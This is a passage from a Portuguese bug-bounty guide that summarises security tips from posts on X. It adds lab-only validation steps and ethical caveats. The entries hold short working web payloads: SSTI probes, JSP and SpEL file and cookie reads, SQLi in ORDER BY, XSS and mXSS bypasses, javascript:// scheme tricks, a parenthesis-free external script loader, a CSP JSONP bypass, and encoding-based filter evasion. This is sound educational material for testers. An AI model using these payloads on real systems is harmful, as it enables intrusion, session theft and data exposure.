**Princípio e por que importa.** Cada engine tem um alfabeto. Um único canário polyglot (284) ajuda no primeiro contato; esta lista nomeia dialetos para o segundo passo, quando você já suspeita de template. A 284 traz um extra SSTI no canário único. Esta é a tabela de sintaxes e o critério explícito (49).

**Quando se aplica.** Em campos que voltam em e-mail, PDF, nome renderizado ou página gerada no servidor.

**Como validar em alvo autorizado ou laboratório.** 1) Envie 7*7 literal e as formas do post, uma a uma, na sua conta. 2) Pare no primeiro 49. 3) Relate a avaliação; não pule para RCE nem leia arquivos de terceiros.

**Exemplo hipotético.** Hipótese: o assunto do e-mail de boas-vindas com {{7*7}} chega como 49 na sua caixa.

**Evidência e critério de sucesso.** O input e o output 49 no artefato que você controla.

**Armadilha e falso positivo.** Alguns apps ecoam 49 por acaso (cache, outro campo). Confirme que a expressão foi a causa.

**Fonte no X.** [@therceman — 11/09/2023 — post](https://x.com/therceman/status/1701238484474683613)

*Resumo fiel do post:* @therceman lista payloads SSTI ({7*7}, *{7*7}, {{7*7}}, [[7*7]], ${7*7}, @(7*7), <%= 7*7 %>, #{7*7} e variantes). Se avaliados como 49, o alvo é vulnerável.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 319. SSTI em JSP/EL: ${2*2} detecta; ${header.cookie} demonstra impacto com o cookie da sua própria sessão

**Categoria:** APIs e GraphQL

**Princípio e por que importa.** EL lê o mapa header. Depois da detecção aritmética, um objeto acessível (header) prova leitura de dados da requisição — no seu teste, os cookies da sua sessão. Mais específico que a lista de dialetos (311): detector ${2*2} e um gadget nomeado de impacto, sem pular para RCE.

**Quando se aplica.** Quando ${7*7} ou ${2*2} já avaliou e o stack parece Java/JSP.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme ${2*2}→4 no seu input. 2) Peça ${header.cookie} e verifique se o cookie da sua sessão aparece. 3) Mascarar o valor no relatório. 4) Não combine com XSS contra terceiros.

**Exemplo hipotético.** Hipótese: o campo nome no PDF com ${2*2} imprime 4; ${header.cookie} imprime o JSESSIONID da sua conta de laboratório.

**Evidência e critério de sucesso.** As duas renderizações, com o cookie mascarado.

**Armadilha e falso positivo.** Extrair cookies de outras pessoas ou manter sessão alheia sai do escopo ético deste guia.

**Fonte no X.** [@therceman — 29/07/2023 — post](https://x.com/therceman/status/1685323705298075648)

*Resumo fiel do post:* @therceman: se a SSTI for expression language de JSP, tente ${header.cookie} para extrair cookies do usuário logado, em combinação com XSS. Para testar JSP SSTI, use ${2*2}; se aparecer 4, está ok.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 329. ORDER BY / orderby= é um dos melhores lugares para testar SQLi — a cláusula já espera identificadores, não só literais

**Categoria:** APIs e GraphQL

**Princípio e por que importa.** ORDER BY aceita nomes de coluna e expressões. Um validador que só cita interpola o valor, abrindo avaliação SQL sem o teatro de AND 1=1 em um WHERE já parametrizado. Distinto dos oráculos 287–289 (aritmética, barra, !!0 em IDs): aqui o ponto de injeção nomeado é a ordenação.

**Quando se aplica.** Em listagens com sort= / order= / orderby= / orderBy no query ou JSON.

**Como validar em alvo autorizado ou laboratório.** 1) Ordene por um campo legítimo. 2) Tente uma expressão inofensiva (um número de coluna, ou uma operação sobre o campo que você já pode ver). 3) Se a ordem mudar de um jeito que só a expressão explica, documente. 4) Não extraia tabelas alheias.

**Exemplo hipotético.** Hipótese: GET /items?orderby=price funciona; orderby=price,(select(1)) devolve 200 com a mesma lista ou um erro SQL explícito na sua conta.

**Evidência e critério de sucesso.** Os dois requests e a diferença de ordem ou de erro, sem dump.

**Armadilha e falso positivo.** Alguns apps mapeiam orderby a um enum no código — um 400 não é injeção. A imagem extra não foi transcrita.

**Fonte no X.** [@therceman — 21/08/2022 — post](https://x.com/therceman/status/1561379694930526210)

*Resumo fiel do post:* @therceman: o melhor lugar para checar SQLi é a cláusula Order By em query ou body. Exemplo: orderby=asc,(SQL PAYLOAD). Há imagem complementar; o exemplo textual basta.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 386. SpEL sem RCE: dá para demonstrar impacto lendo um arquivo inofensivo da própria aplicação (por exemplo cmdline) em Base64

**Categoria:** APIs e GraphQL

**Princípio e por que importa.** Expression Language permite reflexão Java. Depois da detecção aritmética (311), um read controlado prova impacto sem pular para shell. O post traz um gadget específico. No guia, o path de produção /etc/passwd não é o primeiro passo: use um arquivo que só fala da própria app ou do seu lab (cmdline, um canário que você gravou).

**Quando se aplica.** Quando ${...} ou T( ) já avaliou em stack Java e RCE não é alcançável ou não é necessária para o relatório.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme a avaliação (2*2). 2) Peça a leitura de um arquivo de impacto mínimo (cmdline do processo, ou um tmp seu). 3) Mascarar o resultado. 4) Não avance para escrita ou para arquivos de usuários.

**Exemplo hipotético.** Hipótese: o campo nome no PDF avalia T(...) e devolve o cmdline do renderer em Base64, sem você conseguir Runtime.exec.

**Evidência e critério de sucesso.** A expressão e o recorte decodificado mascarado.

**Armadilha e falso positivo.** O snippet do tweet é dual-use. Não o use para varrer /etc ou para persistência.

**Fonte no X.** [@NinadMishra5 — 12/07/2023 — post](https://x.com/NinadMishra5/status/1679260094104580098)

*Resumo fiel do post:* @NinadMishra5: se você consegue injeção SpEL mas não chega a RCE, tente exfiltrar um arquivo com encoding Base64 usando T(java.util.Base64)... e FileUtils.readFileToString em um path (o tweet cita /proc/self/cmdline).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Lógica de negócio, pagamentos e estados

### 331. Em produção, cartões de teste/demo (Stripe e afins) não deveriam concluir compra — evidência é uma autorização de $0 no seu laboratório, não um produto grátis

**Categoria:** Lógica de negócio, pagamentos e estados

**Princípio e por que importa.** Gateways separam chaves de teste e de produção. Se a chave sk_test (ou um BIN de cartão de teste) é aceita no checkout real, o pedido não gera cobrança verdadeira — prejuízo para o comerciante e distorção de estoque. O post menciona 'itens de graça'. O guia traduz isso para evidência mínima: um pedido seu que o gateway marca como test/demo, seguido de cancelamento, não um saque de mercadoria.

**Quando se aplica.** Em checkouts Stripe/Braintree/Adyen in-scope, depois de ler se a política aceita testes de pagamento.

**Como validar em alvo autorizado ou laboratório.** 1) Use apenas cartões de teste documentados do próprio gateway, num valor mínimo. 2) Se o pedido for criado como pago, tire print do status 'test/demo', cancele ou peça estorno (340). 3) Não compre em quantidade nem revenda.

**Exemplo hipotético.** Hipótese: o checkout de produção aceita o cartão de teste 4242… e cria uma assinatura 'active' na sua conta, sem invoice real.

**Evidência e critério de sucesso.** O pedido, o ID da intenção de pagamento marcado como test, e o cancelamento.

**Armadilha e falso positivo.** Alguns programas proíbem qualquer transação. Cartão de terceira pessoa é fraude, não bounty.

**Fonte no X.** [@therceman — 16/03/2023 — post](https://x.com/therceman/status/1636412045829738497)

*Resumo fiel do post:* @therceman: não esqueça de testar credenciais de cartão de teste/demo em sites que usam Stripe ou outro pagamento; se tiver sorte, leva itens ou assinaturas de graça. Há imagem.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## Sessão, OAuth e ATO

### 321. Self-XSS vira stored se um valor no localStorage reflete e um login CSRF faz a vítima entrar na sua conta

**Categoria:** Sessão, OAuth e ATO

**Princípio e por que importa.** O localStorage é por origem, não por usuário lógico. Se o app reflete uma chave na sessão autenticada e você consegue fazer a vítima autenticar-se como você (login CSRF), o payload que só rodava 'na sua conta' passa a rodar no browser dela, na origem do alvo. Cadeia específica (LS + login CSRF), distinta de self-XSS genérico e da 188 (login CSRF em OAuth).

**Quando se aplica.** Quando um parâmetro seu é gravado no localStorage e relido após o login, e o login aceita POST cross-site sem token.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme a reflexão no LS da sua conta. 2) Verifique se um POST de login sem token autentica. 3) Monte o PoC só com contas que você controla (A grava, B é 'forçada' a logar como A no seu laboratório). 4) Não ataque usuários reais.

**Exemplo hipotético.** Hipótese: /login sem CSRF aceita a conta A; o dashboard lê LS.theme. A grava o canário no tema, B ao 'logar' como A via form cross-site passa a executar o canário no alvo.example.

**Evidência e critério de sucesso.** O item no LS, o POST de login CSRF no seu lab e a execução na segunda conta/perfil.

**Armadilha e falso positivo.** Sem o login CSRF (ou outro auto-login), continua self-XSS — muitos programas pagam pouco ou nada.

**Fonte no X.** [@therceman — 13/06/2023 — post](https://x.com/therceman/status/1668569130818064385)

*Resumo fiel do post:* @therceman: além de cache poisoning, dá para transformar self-XSS em stored XSS com (1) valor refletido no localStorage e (2) login CSRF (auto-login). Ao forçar o usuário a logar na sua conta, o self-XSS grava stored XSS no localStorage.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 330. Checklist JWT: além de alg=none, verifique segredo vazado, ausência de verificação, token eterno, emissão no cliente, RS256→HS256 e JWKS

**Categoria:** Sessão, OAuth e ATO

**Princípio e por que importa.** A 271 isolou alg=none. Esta ficha é o plano de testes em volta do mesmo artefato: oito hipóteses distintas, cada uma com evidência própria, sem transformar o checklist em oito exploits. Não repetimos o procedimento de none. O valor é o inventário e a ordem de checagem.

**Quando se aplica.** Quando a sessão ou a API usa JWT visível (cookie, bearer, localStorage).

**Como validar em alvo autorizado ou laboratório.** 1) Inspecione o header (alg, kid) e o payload (exp, iss) do seu token. 2) Procure o segredo em repos e JS in-scope, sem brute-force pesado. 3) Se o alg for RS256, teste no laboratório se HS256 com a chave pública como segredo é aceito — só no seu token. 4) JWKS: veja se o kid aponta para uma URL que você controlaria; não sequestre a chave do programa. 5) Token sem exp ou emitido no cliente entra no relatório com o impacto real (reenvio eterno da sua sessão).

**Exemplo hipotético.** Hipótese: seu JWT não tem exp e o /me ainda aceita uma cópia de semanas depois. Isso é o item 'never expiring', não um none.

**Evidência e critério de sucesso.** O token (mascarado), o item do checklist que falhou e o request que prova.

**Armadilha e falso positivo.** Brute-force pesado de segredo JWT pode violar a política. JWKS spoofing contra infraestrutura de terceiros está fora.

**Fonte no X.** [@therceman — 02/07/2022 — post](https://x.com/therceman/status/1543266957012729866)

*Resumo fiel do post:* @therceman publica um JWT Token Checklist: none permitido; segredo vazado; servidor nunca checa o segredo; segredo adivinhável; token que nunca expira; token gerado no cliente; trocar RS256 por HS256; JWKS spoofing.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 398. Allowlist OAuth do tipo *.example.com pode aceitar attacker.com/.example.com — o host efetivo é o do atacante (RFC 9700)

**Categoria:** Sessão, OAuth e ATO

**Princípio e por que importa.** Alguns matchers tratam o sufixo da string, não o hostname parseado. attacker.com/.example.com parece terminar em .example.com na comparação ingênua, mas o browser e o resolvedor usam o host attacker.com. Tese textual completa, com URLs expandidas pela API. Distinto de 269 (ğ→?) e de 303 (outros pontos): aqui o truque é path versus host numa allowlist de redirect_uri/origin.

**Quando se aplica.** Em app OAuth/OIDC cuja policy lista wildcards de domínio para redirect_uri, post_logout ou origins.

**Como validar em alvo autorizado ou laboratório.** 1) Leia quais URLs a allowlist aceita. 2) Teste, no app de laboratório que você controla (ou num cliente OAuth de teste autorizado), um redirect_uri no formato host-seu/.dominio-permitido. 3) Veja se o código/token é enviado ao seu host. 4) Só contas e clientes seus.

**Exemplo hipotético.** Hipótese: redirect_uri precisa 'terminar' em .alvo.example. https://seu-lab.example/.alvo.example é aceito e o authorization code chega no seu lab.

**Evidência e critério de sucesso.** A allowlist, a URI enviada e o destino efetivo do código (na sua app).

**Armadilha e falso positivo.** RFC 9700 descreve o problema e mitigações. Nem toda biblioteca ainda é vulnerável; reproduza. Não capture códigos de usuários reais.

**Fonte no X.** [@ahmtbrt07 — 10/05/2025 — post](https://x.com/ahmtbrt07/status/1921266154296771065)

*Resumo fiel do post:* @ahmtbrt07: segundo a RFC 9700, é possível contornar o filtro de padrão *.example.com num fluxo OAuth com uma URL que o t.co expande para http://attacker.com/.example.com, a qual resolve para o domínio controlado pelo atacante (http://attacker.com).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

## XSS e cliente

### 301. No XSS, teste o canário antes, depois e no lugar do valor original — às vezes só uma posição quebra o contexto

**Categoria:** XSS e cliente

**Princípio e por que importa.** Filtros e concatenadores tratam prefixo, sufixo e substituição como strings diferentes. Um valor que 'protege' o começo (aspas, hash, encoding) pode deixar o final cru, ou o contrário. Distinto dos encodings (294–296): aqui a variável é a posição relativa ao valor legítimo, não o alfabeto do canário.

**Quando se aplica.** Quando o parâmetro já tem um valor padrão (nome, URL, token parcial) e o canário sozinho não executa.

**Como validar em alvo autorizado ou laboratório.** 1) Envie o canário substituindo o valor. 2) Prefixando o valor original. 3) Sufixando-o. 4) Compare o HTML/JS nas três respostas, na sua sessão. 5) Não invente o gadget da imagem do post.

**Exemplo hipotético.** Hipótese: ?name=Ana reflete dentro de aspas; ?name=Ana"><i>c</i> quebra o atributo, enquanto ?name="><i>c</i> é encoded no começo.

**Evidência e critério de sucesso.** Os três HTML lado a lado e o canário visível só na posição que funcionou.

**Armadilha e falso positivo.** Uma posição que 'funciona' em self-XSS ainda precisa de contexto (stored vs refletido) antes do título.

**Fonte no X.** [@therceman — 23/09/2023 — post](https://x.com/therceman/status/1705697716414648535)

*Resumo fiel do post:* @therceman: ao testar XSS, considere onde injeta o payload — antes do valor original, depois dele, ou substituindo-o. Às vezes o payload só funciona se for adicionado no fim (ou no começo) do valor original.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 302. mXSS com select+style: o browser descarta o style; o sanitizer pode achar que o que está dentro é seguro

**Categoria:** XSS e cliente

**Princípio e por que importa.** Sanitizers baseados em árvore antiga e o parser do browser discordam sobre o que um </select> faz no meio de um <style>. O markup mutation (mXSS) nasce desse desacordo, não de 'esconder' um script óbvio. O post menciona WAF/sanitizers. Usamos a tese como teste do sanitizer do próprio app, com o markup que o texto cita — não como receita para furar WAF de borda.

**Quando se aplica.** Quando o app aceita um subset de HTML e remove script/svg soltos, mas deixa select ou style passarem.

**Como validar em alvo autorizado ou laboratório.** 1) Envie o canário simples e veja o que sobra. 2) Aplique a sequência select/style/svg que o post escreve, com um canário no lugar de alert. 3) Compare o HTML persistido com o que o browser parseia. 4) Só a sua conta.

**Exemplo hipotético.** Hipótese: a bio aceita <select> e <style>. Depois do sanitizer, o browser reconstrói um svg que dispara o canário no preview da sua sessão.

**Evidência e critério de sucesso.** O HTML salvo e o parse real no browser da sua conta.

**Armadilha e falso positivo.** Sanitizers modernos (DOMPurify atualizado) já cobrem vários mXSS; reproduza antes de reportar. Não trate 'passar da CDN' como meta.

**Fonte no X.** [@therceman — 21/09/2023 — post](https://x.com/therceman/status/1704903422040785392)

*Resumo fiel do post:* @therceman sugere o truque mXSS de <select><style></select> seguido de <svg onload=...> e </style>: o browser remove a tag style, enquanto o sanitizer/WAF pensa que o HTML dentro de style é seguro.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 306. Parta atributos HTML entre várias entradas (posts ou comentários) quando o filtro olha cada uma isolada

**Categoria:** XSS e cliente

**Princípio e por que importa.** O sanitizer que vê um comentário por vez pode aceitar <img src=' num post e x' onerror=canário> no seguinte, se a página os concatenar no mesmo HTML. A tese do split entre múltiplas entradas está no texto. Não descrevemos o markup da imagem além dessa ideia.

**Quando se aplica.** Em feeds, comentários ou mensagens que o app junta na mesma página na ordem de criação.

**Como validar em alvo autorizado ou laboratório.** 1) Crie duas entradas suas consecutivas. 2) Divida um tag simples (abertura numa, resto na outra) e veja o HTML combinado. 3) Canário apenas nas suas entradas.

**Exemplo hipotético.** Hipótese: o comentário 1 grava <i e o 2 grava >c</i>; a página do thread renderiza <i>c</i> entre os dois.

**Evidência e critério de sucesso.** Os dois bodies salvos e o HTML combinado da página.

**Armadilha e falso positivo.** Se cada entrada vai para um shadow DOM separado, não há concatenação. Sem a imagem, não afirmamos um gadget específico.

**Fonte no X.** [@therceman — 14/09/2023 — post](https://x.com/therceman/status/1702393044400742794)

*Resumo fiel do post:* @therceman: é possível contornar o filtro XSS usando várias entradas, como posts ou comentários, para dividir atributos de tags HTML entre elas. Há imagem; o recorte visual não foi inventado.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 307. Quando atributos de img são removidos, input type=image ainda é um elemento com src

**Categoria:** XSS e cliente

**Princípio e por que importa.** Listas negras de tags costumam incluir img e esquecer input com type=image, que também aceita src e pode disparar um fetch. O texto nomeia a substituição. Não inventamos outros types que a imagem talvez mostre.

**Quando se aplica.** Quando <img src=canário> é stripped mas outros inputs passam no HTML permitido.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme que img some. 2) Envie <input type=image src=seu-canario> na sua conta. 3) Veja se o src permanece e se o browser pede a URL.

**Exemplo hipotético.** Hipótese: a assinatura do perfil remove img e deixa o input type=image com o seu src de laboratório, que recebe o GET.

**Evidência e critério de sucesso.** O HTML persistido e o hit no canário.

**Armadilha e falso positivo.** Alguns sanitizers bloqueiam qualquer src. Sem execução, é só HTML injection.

**Fonte no X.** [@therceman — 13/09/2023 — post](https://x.com/therceman/status/1702023350480970172)

*Resumo fiel do post:* @therceman: você pode usar <input type=image> quando os atributos da tag <img> são removidos. Há imagem complementar.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 308. img com src aberto (sem aspas fechadas) pode vazar o que vem depois no HTML da página

**Categoria:** XSS e cliente

**Princípio e por que importa.** Se você controla o começo de um src sem aspas e o HTML seguinte (CSRF token, e-mail, próximo atributo) é consumido como parte da URL até a próxima aspa, o browser pede essa URL ao seu canário — levando o sufixo como path ou query. A tese (src aberto → disclosure) está no texto. Não montamos o markup exato da imagem.

**Quando se aplica.** Quando um campo seu cai num atributo src ou href sem encoding de aspas.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique o atributo aberto no fonte. 2) Aponte o prefixo para um canário seu. 3) Leia o que chegou no access log (token, e-mail) e reporte com o valor mascarado. 4) Só dados da sua sessão ou de contas que você controla.

**Exemplo hipotético.** Hipótese: <img src=https://canario.lab/ seguido, no HTML, de valor='csrf_abc'. Seu log mostra GET /valor='csrf_abc'.

**Evidência e critério de sucesso.** O HTML com o src aberto e o recorte mascarado no log do canário.

**Armadilha e falso positivo.** Sem o pedido HTTP real, não há disclosure. Não use isso para extrair tokens de outras pessoas.

**Fonte no X.** [@therceman — 13/09/2023 — post](https://x.com/therceman/status/1702021456048103827)

*Resumo fiel do post:* @therceman: disclosure de informação a partir de uma página usando a tag <img> com o atributo src não fechado. Há imagem; o layout visual não foi transcrito.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 310. Se a allowlist exige um scheme 'http(s)', javascript://host%0aalert ainda pode ser um URL aceito

**Categoria:** XSS e cliente

**Princípio e por que importa.** javascript://host parece uma URL com host para filtros ingênuos. A quebra de linha depois do host inicia o statement JS no browser, fora do que o validador leu como 'URL http-like'. Combina scheme javascript: (312) com terminadores de linha (285), no cenário específico de allowlist de scheme.

**Quando se aplica.** Em href, redirect ou preview que exigem que a string 'pareça' uma URL com host.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme que javascript:alert é bloqueado. 2) Tente javascript://test.com com os terminadores do post e um canário no lugar de alert. 3) Ative o link só no seu laboratório.

**Exemplo hipotético.** Hipótese: o campo website exige '://'. javascript://x%0a/*canario*/ passa no validador e executa no clique da sua página de perfil.

**Evidência e critério de sucesso.** O valor aceito e o comportamento no browser da sua sessão.

**Armadilha e falso positivo.** Browsers endureceram javascript: em vários contextos. Reproduza. Não use isso contra terceiros.

**Fonte no X.** [@therceman — 11/09/2023 — post](https://x.com/therceman/status/1701244901097148525)

*Resumo fiel do post:* @therceman: quando o app só aceita URLs com um scheme específico, tente javascript://test.com e use %0a, %0d, %E2%80%A8 ou %E2%80%A9 para montar o payload — exemplo: javascript://test.com%0aalert(1).

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 312. Onde o scheme javascript: ainda entra: href, iframe src, form action e button formaction (embed/object no Firefox)

**Categoria:** XSS e cliente

**Princípio e por que importa.** Filtros que só olham <a href> deixam o mesmo scheme em action ou formaction. O inventário do post é o checklist de sinks, não um bypass de WAF. Distinto de entidades no meio de javascript: (296): aqui o que muda é o atributo hospedeiro.

**Quando se aplica.** Quando você controla uma URL que o HTML vai colocar num desses atributos.

**Como validar em alvo autorizado ou laboratório.** 1) Identifique qual atributo reflete a sua URL. 2) Teste javascript: com um canário inofensivo (void 0 / URL de laboratório). 3) No Firefox, se o app gerar embed/object, inclua esses dois. 4) Só a sua sessão.

**Exemplo hipotético.** Hipótese: o 'botão de pagamento' usa formaction com a URL que você gravou; javascript:void(0) executa no clique da sua conta de teste.

**Evidência e critério de sucesso.** O atributo final no HTML e o comportamento ao ativar o controle.

**Armadilha e falso positivo.** O exemplo alert do tweet é ilustração. Prefira canário.

**Fonte no X.** [@therceman — 10/09/2023 — post](https://x.com/therceman/status/1700934015929270595)

*Resumo fiel do post:* @therceman lista lugares para injetar o protocolo JavaScript (javascript:alert(1337)): a href, iframe src, form action, form>button formaction; no Firefox, também embed src e object data.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 313. UTF-8 overlong (%C0%8A, %C0%BC…) é outro alfabeto para bytes que o filtro já bloqueou em ASCII

**Categoria:** XSS e cliente

**Princípio e por que importa.** Decoders permissivos aceitam sequências overlong que a RFC 3629 rejeitaria, reconstituindo <, aspas ou CR/LF depois que o filtro olhou a string crua. O post cita WAF. Enquadramos como teste do decoder do próprio app (XSS/CRLF), com canário — não como evasão de WAF de borda.

**Quando se aplica.** Quando <, aspas ou %0d%0a literais são removidos, mas a aplicação ainda decodifica UTF-8 de forma frouxa.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o bloqueio do caractere simples. 2) Envie as formas overlong do post no mesmo parâmetro. 3) Veja se o header ou o HTML final contém o caractere decodificado. 4) Evidência mínima na sua sessão.

**Exemplo hipotético.** Hipótese: %3C é stripped; %C0%BC reaparece como < no HTML da busca da sua conta.

**Evidência e critério de sucesso.** O byte enviado e o caractere resultante no sink.

**Armadilha e falso positivo.** Servidores modernos rejeitam overlong. Sem decodificação, não há achado.

**Fonte no X.** [@therceman — 09/09/2023 — post](https://x.com/therceman/status/1700582013999235288)

*Resumo fiel do post:* @therceman descreve overlong UTF-8: 2 ou 3 bytes que decodificam para o original — %C0%8A/%E0%80%8A → %0A, equivalentes para %0D, %3E, %3C, %22 e %27. Menciona XSS, CRLF e WAF bypass.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 314. Quando () estão bloqueados no sink JS, createElement com backticks e append template ainda montam um script

**Categoria:** XSS e cliente

**Princípio e por que importa.** Tagged templates e acesso por colchetes evitam os tokens ( ) que alguns filtros de sink procuram. O script externo deve ser um canário seu, não um kit de ataque. É a substituição explícita de alert() quando o filtro bloqueia parênteses — teste de sink, não de WAF de borda.

**Quando se aplica.** Em um XSS já refletido/stored no seu contexto, quando alert(1) ou fetch() são cortados pelos parênteses.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme que () disparam o filtro. 2) Use a sequência do post apontando s.src para um JS seu que só faz um ping. 3) Não hospede payload de sessão alheia.

**Exemplo hipotético.** Hipótese: o campo bio executa JS mas remove '('. A sequência com backticks carrega //canario.lab/x.js e o access log registra o GET.

**Evidência e critério de sucesso.** O fonte persistido e o hit no seu JS.

**Armadilha e falso positivo.** CSP script-src estrita impede o script externo. Relato honesto se só o createElement passou sem carregar.

**Fonte no X.** [@therceman — 09/09/2023 — post](https://x.com/therceman/status/1700488307400966414)

*Resumo fiel do post:* @therceman mostra como injetar um script externo via XSS sem parênteses: s = document.createElement`script`; s.src = "//path.to/external.js"; document["body"].append`${s}`.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 315. CSP que permite um domínio Google pode reabrir um callback JSONP antigo (/o/oauth2/revoke?callback=)

**Categoria:** XSS e cliente

**Princípio e por que importa.** script-src que inclui contas Google (ou CDNs amplas) herda endpoints JSONP históricos cujo parâmetro callback vira execução. A CSP 'permite Google' não é o mesmo que 'só carrega APIs oficiais estáticas'. Distinto de 365 (origem CSP dangling/unclaimed): aqui o domínio é válido e o problema é o callback JSONP nomeado no post.

**Quando se aplica.** Quando a CSP lista accounts.google.com, www.google.com ou similar e você já tem um XSS que só não executa por falta de script-src 'unsafe-inline'.

**Como validar em alvo autorizado ou laboratório.** 1) Leia a CSP. 2) Se um host Google estiver permitido, teste o path citado só no seu laboratório, com um callback canário. 3) Verifique se o endpoint ainda existe e devolve JS. 4) Não abuse de cotas Google; uma prova basta.

**Exemplo hipotético.** Hipótese: a CSP permite https://accounts.google.com. Um XSS seu carrega /o/oauth2/revoke?callback=canario e o browser executa a resposta.

**Evidência e critério de sucesso.** A CSP, o request ao endpoint e a execução no seu contexto.

**Armadilha e falso positivo.** Google já fechou vários JSONP; um 404 atual é FP. Confirme na data do teste, não pela data do tweet.

**Fonte no X.** [@therceman — 08/09/2023 — post](https://x.com/therceman/status/1700234645768433876)

*Resumo fiel do post:* @therceman republica sua primeira dica (23/08/2021): bypass de CSP usando domínio Google — /o/oauth2/revoke?callback=alert(1);console.log — e diz que ainda funcionava então.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 316. GBK/multibyte (嘊, 嘍, 嘾…) pode reconstituir CR, LF, < e aspas depois de um decoder de charset legado

**Categoria:** XSS e cliente

**Princípio e por que importa.** Em páginas ou respostas declaradas como GBK/GB2312, o último byte de certos caracteres Unicode vira um metacaractere ASCII. O filtro que olhou UTF-8 não viu o CR/LF ou o < resultante. Distinto do overlong UTF-8 (313): outro charset, outra tabela, mesmo objetivo de evidência (canário no sink).

**Quando se aplica.** Quando o Content-Type ou um meta charset indica GBK/GB2312, ou o app aceita um charset no pedido.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme o charset da resposta. 2) Envie os caracteres ou bytes que o post lista. 3) Veja se o sink (HTML ou header) contém o metacaractere. 4) Só a sua sessão; evidência mínima de CRLF (um header canário).

**Exemplo hipotético.** Hipótese: ?q=嘼 vira < no HTML GBK da busca da sua conta.

**Evidência e critério de sucesso.** O charset observado e o byte/caractere resultante.

**Armadilha e falso positivo.** Sem charset legado, esses caracteres permanecem literais. Não apresente isso como bypass universal de WAF.

**Fonte no X.** [@therceman — 07/09/2023 — post](https://x.com/therceman/status/1699836288822833534)

*Resumo fiel do post:* @therceman lista o ataque GBK/multibyte: caracteres cujo UTF-8 (p.ex. %E5%98%8A) decodifica, num charset legado, para %0A, %0D, %3E, %3C, %22 e %27. Menciona XSS, CRLF e WAF bypass.

*Elaboração deste guia:* o procedimento, o exemplo hipotético, o critério de evidência e as ressalvas éticas acima são aprofundamento do guia, não citação integral do autor. O tweet original pode estar truncado; não inventamos o trecho cortado.

### 320. Aspas não escapadas num iframe src: srcdoc pode virar o documento do iframe

**Categoria:** XSS e cliente

**Princípio e por que importa.** Se você fecha o src cedo, um atributo irmão srcdoc define o HTML interno do iframe. É um sink clássico quando o filtro só olhou o valor de src. O post menciona WAF de um fornecedor. Avaliamos pelo contexto: a técnica útil é a quebra de atributo + srcdoc no próprio app.

**Quando se aplica.** Quando um parâmetro seu cai em <iframe src="..."> e as aspas saem literais.

**Como validar em alvo autorizado ou laboratório.** 1) Confirme a reflexão e as aspas cruas. 2) Feche o src e abra srcdoc com um canário simples (ou a ideia unicode do post, se o HTML a confirmar). 3) Só a sua sessão.

**Exemplo hipotético.** Hipótese: ?link=qwe" srcdoc="<i>c</i> produz um iframe cujo documento é <i>c</i>.

**Evidência e critério de sucesso.** O HTML final do iframe na sua página.

